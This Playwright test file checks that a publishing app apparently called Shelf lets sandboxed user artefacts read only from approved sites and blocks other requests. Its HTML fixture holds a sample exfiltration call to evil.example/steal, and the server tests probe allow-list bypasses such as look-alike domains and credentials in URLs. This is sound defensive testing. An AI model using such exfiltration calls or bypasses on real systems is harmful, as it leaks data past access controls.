import { test, expect } from '@playwright/test';
import { publish, signIn } from './helpers';

test.skip(!!process.env.SITE_URL, 'Needs the dev sign-in link');

const CODE = `<!doctype html><title>Weather</title><p id="ok">…</p><p id="bad">…</p><p id="post">…</p>
<script>
  const say = (id, t) => (document.getElementById(id).textContent = t);
  fetch('https://api.open-meteo.com/v1/forecast?latitude=51.5&longitude=0&current=temperature_2m')
    .then((r) => r.json()).then((j) => say('ok', 'temp:' + typeof j.current.temperature_2m), (e) => say('ok', 'error:' + e.message));
  fetch('https://evil.example/steal?x=1').then(() => say('bad', 'sent'), (e) => say('bad', 'refused:' + e.message));
  fetch('https://api.open-meteo.com/v1/forecast', { method: 'POST', body: 'x' }).then(() => say('post', 'sent'), (e) => say('post', 'refused:' + e.message));
</script>`;

test('artefacts read from approved sites through Shelf; nothing else, no sending', async ({ page }) => {
  await signIn(page);
  await publish(page, { title: 'Weather', content: CODE });
  const f = page.frameLocator('iframe.frame');
  await expect(f.locator('#ok')).toHaveText('temp:number', { timeout: 20_000 });
  await expect(f.locator('#bad')).toHaveText(/^refused:Shelf can’t read from evil.example yet/);
  await expect(f.locator('#post')).toHaveText(/^refused:Shelf only lets artefacts read/);

  // The server checks too.
  expect((await page.request.get('/api/fetch?url=' + encodeURIComponent('https://evil.example/'))).status()).toBe(403);
  expect((await page.request.get('/api/fetch?url=' + encodeURIComponent('http://api.open-meteo.com/v1/forecast'))).status()).toBe(403);
});

test('web data: the server refuses what is not on the list', async ({ request }) => {
  const get = (u: string) => request.get('/api/fetch?url=' + encodeURIComponent(u));
  expect((await get('https://api.open-meteo.com.evil.example/')).status()).toBe(403);
  expect((await get('https://user:pw@api.open-meteo.com/v1/forecast')).status()).toBe(403);
  expect((await get('not a url')).status()).toBe(400);
  expect((await request.get('/api/fetch')).status()).toBe(400);
  const ok = await get('https://api.frankfurter.dev/v1/latest?from=EUR&to=USD');
  expect(ok.status()).toBe(200);
  const body = await ok.json();
  expect(body.status).toBe(200);
  expect(JSON.parse(body.body).base).toBe('EUR');
});
